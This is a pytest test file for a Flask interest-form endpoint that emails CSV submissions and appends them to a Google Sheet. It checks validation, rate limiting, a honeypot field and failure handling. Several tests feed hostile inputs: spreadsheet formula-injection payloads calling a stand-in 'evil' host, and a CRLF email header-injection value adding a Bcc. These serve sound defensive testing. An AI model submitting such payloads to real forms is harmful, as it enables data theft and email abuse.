"""
Tests for POST /interest-form/submit-form.
Run from server/:  python -m pytest tests
Email is not really sent: Flask-Mail records messages instead while TESTING is on.
"""
import csv
import io

import pytest
from flask import Flask

from app.config import mail
from app.routes import interest_form as route
from app.utils import sheets

VALID = {
    "firstName": "Priya",
    "lastName": "Shah",
    "email": "priya@example.com",
    "phone": "",
    "adult": "yes",
    "guardianName": "",
    "guardianEmail": "",
    "college": "Rutgers",
    "term": "fall-2027",
    "gpa": "3.8",
    "sat": "",
    "act": "",
    "schools": "NYU Stern, Michigan Ross",
    "extracurriculars": "Debate",
    "spokenBefore": "no",
    "consultant": "none",
    "plan": "package",
    "notes": "",
    "agreeTerms": True,
    "guardianConsent": False,
    "smsOptIn": False,
    "website": "",
}


@pytest.fixture
def client():
    app = Flask(__name__)
    app.config.update(
        TESTING=True,
        MAIL_USERNAME="inbox@example.com",
        MAIL_DEFAULT_SENDER="inbox@example.com",
        INTAKE_NOTIFY_TO="founder1@example.com, founder2@example.com",
    )
    mail.init_app(app)
    app.register_blueprint(route.interest_form)
    route.limiter._hits.clear()
    sheets._has_header.clear()
    client = app.test_client()
    return client


def post(client, body, ip="1.2.3.4"):
    with mail.record_messages() as outbox:
        res = client.post("/interest-form/submit-form", json=body, headers={"X-Forwarded-For": ip})
    return res, outbox


def read_csv(message):
    attachment = message.attachments[0]
    text = attachment.data.decode("utf-8-sig")
    return attachment, list(csv.reader(io.StringIO(text)))


def test_valid_submission_emails_founders_with_csv(client):
    res, outbox = post(client, VALID)
    assert res.status_code == 200 and res.get_json() == {"success": True}
    assert len(outbox) == 1
    msg = outbox[0]
    assert msg.recipients == ["founder1@example.com", "founder2@example.com"]
    assert msg.reply_to == "priya@example.com"
    assert msg.subject == "New interest form: Priya Shah"
    assert "Schools considering: NYU Stern, Michigan Ross" in msg.body

    attachment, rows = read_csv(msg)
    assert attachment.filename.startswith("interest-form-") and attachment.filename.endswith(".csv")
    assert attachment.content_type == "text/csv"
    header, row = rows
    assert dict(zip(header, row))["Email"] == "priya@example.com"
    assert dict(zip(header, row))["Agreed to Terms & Privacy"] == "Yes"


def test_unknown_fields_are_ignored(client):
    res, outbox = post(client, {**VALID, "role": "admin", "isPaid": True})
    assert res.status_code == 200
    header, _ = read_csv(outbox[0])[1]
    assert "role" not in header and "isPaid" not in header


def test_missing_answers_return_field_errors(client):
    res, outbox = post(client, {**VALID, "firstName": " ", "email": "nope", "agreeTerms": False})
    assert res.status_code == 400
    errors = res.get_json()["errors"]
    assert set(errors) == {"firstName", "email", "agreeTerms"}
    assert outbox == []


def test_under_18_needs_guardian(client):
    res, _ = post(client, {**VALID, "adult": "no"})
    assert res.status_code == 400
    assert {"guardianName", "guardianEmail", "guardianConsent"} <= set(res.get_json()["errors"])

    ok = {**VALID, "adult": "no", "guardianName": "Anita Shah", "guardianEmail": "anita@example.com", "guardianConsent": True}
    res, outbox = post(client, ok)
    assert res.status_code == 200
    assert outbox[0].subject.endswith("(under 18)")


def test_guardian_fields_dropped_for_adults(client):
    res, outbox = post(client, {**VALID, "guardianName": "Someone", "guardianConsent": True})
    assert res.status_code == 200
    header, row = read_csv(outbox[0])[1]
    values = dict(zip(header, row))
    assert values["Parent/guardian name"] == "" and values["Parent/guardian consent"] == "No"


@pytest.mark.parametrize("field,value", [("gpa", "7"), ("sat", "2000"), ("act", "40"), ("term", "summer-2027"), ("adult", "maybe")])
def test_out_of_range_values_rejected(client, field, value):
    res, _ = post(client, {**VALID, field: value})
    assert res.status_code == 400 and field in res.get_json()["errors"]


def test_sms_opt_in_needs_phone(client):
    res, _ = post(client, {**VALID, "smsOptIn": True})
    assert res.status_code == 400 and "phone" in res.get_json()["errors"]


def test_honeypot_pretends_success_and_sends_nothing(client):
    res, outbox = post(client, {**VALID, "website": "http://spam.example"})
    assert res.status_code == 200 and outbox == []


def test_rate_limit_per_ip(client):
    for _ in range(5):
        assert post(client, VALID)[0].status_code == 200
    res, outbox = post(client, VALID)
    assert res.status_code == 429 and outbox == []
    # Someone else is unaffected
    assert post(client, VALID, ip="5.6.7.8")[0].status_code == 200


def test_spreadsheet_formulas_are_neutralised(client):
    res, outbox = post(client, {**VALID, "notes": '=HYPERLINK("http://evil","click")', "lastName": "@Shah"})
    assert res.status_code == 200
    header, row = read_csv(outbox[0])[1]
    values = dict(zip(header, row))
    assert values["Notes"].startswith("'=") and values["Last name"] == "'@Shah"


def test_line_breaks_cannot_reach_email_headers(client):
    res, outbox = post(client, {**VALID, "firstName": "Priya\r\nBcc: victim@example.com"})
    assert res.status_code == 200
    assert "\n" not in outbox[0].subject and "\r" not in outbox[0].subject


def test_bad_bodies_rejected(client):
    assert client.post("/interest-form/submit-form", data="not json", content_type="application/json").status_code == 400
    assert client.post("/interest-form/submit-form", json=["a", "list"]).status_code == 400
    big = {**VALID, "notes": "x" * 40_000}
    assert client.post("/interest-form/submit-form", json=big).status_code == 413


def test_email_failure_returns_generic_error(client, monkeypatch):
    def boom(*args, **kwargs):
        raise RuntimeError("SMTP down: secret details")

    monkeypatch.setattr(route, "send_intake_email", boom)
    res, _ = post(client, VALID)
    assert res.status_code == 502
    assert "secret" not in res.get_data(as_text=True)


# --- Google Sheet ---------------------------------------------------------------


class FakeResponse:
    def __init__(self, data=None, status=200):
        self._data, self.status_code = data or {}, status

    def json(self):
        return self._data

    def raise_for_status(self):
        if self.status_code >= 400:
            raise RuntimeError(f"HTTP {self.status_code}")


class FakeSheets:
    """Stands in for the Google Sheets API: remembers appended rows."""

    def __init__(self, fail=False):
        self.rows, self.fail, self.params = [], fail, []

    def get(self, url, **kwargs):
        return FakeResponse({"values": self.rows[:1]} if self.rows else {})

    def post(self, url, params=None, json=None, **kwargs):
        if self.fail:
            return FakeResponse(status=403)
        assert url.endswith("/values/A1:append")
        self.params.append(params)
        self.rows.extend(json["values"])
        return FakeResponse()


@pytest.fixture
def sheet(client, monkeypatch):
    fake = FakeSheets()
    monkeypatch.setattr(sheets, "_default_session", lambda: fake)
    client.application.config["INTAKE_SHEET_ID"] = "sheet-123"
    return fake


def test_rows_added_to_sheet_with_header_once(client, sheet):
    assert post(client, VALID)[0].status_code == 200
    assert post(client, {**VALID, "firstName": "Sam"})[0].status_code == 200
    header, first, second = sheet.rows
    assert header[1] == "First name" and first[1] == "Priya" and second[1] == "Sam"
    assert dict(zip(header, first))["Transfer term"] == "Fall 2027"
    assert all(p["valueInputOption"] == "RAW" for p in sheet.params)


def test_sheet_keeps_formulas_as_plain_text(client, sheet):
    post(client, {**VALID, "notes": "=IMPORTXML(\"http://evil\",\"//a\")"})
    header, row = sheet.rows
    # RAW input: stored exactly as typed, never evaluated
    assert dict(zip(header, row))["Notes"].startswith("=IMPORTXML")


def test_email_failure_still_succeeds_when_sheet_saved(client, sheet, monkeypatch):
    monkeypatch.setattr(route, "send_intake_email", lambda *a, **k: (_ for _ in ()).throw(RuntimeError("smtp")))
    res, _ = post(client, VALID)
    assert res.status_code == 200 and len(sheet.rows) == 2


def test_sheet_failure_still_succeeds_when_emailed(client, sheet):
    sheet.fail = True
    res, outbox = post(client, VALID)
    assert res.status_code == 200 and len(outbox) == 1


def test_both_failing_returns_error(client, sheet, monkeypatch):
    sheet.fail = True
    monkeypatch.setattr(route, "send_intake_email", lambda *a, **k: (_ for _ in ()).throw(RuntimeError("smtp")))
    res, _ = post(client, VALID)
    assert res.status_code == 502


def test_no_sheet_configured_means_email_only(client, monkeypatch):
    called = []
    monkeypatch.setattr(sheets, "append_row", lambda *a, **k: called.append(a))
    res, outbox = post(client, VALID)
    assert res.status_code == 200 and len(outbox) == 1 and called == []
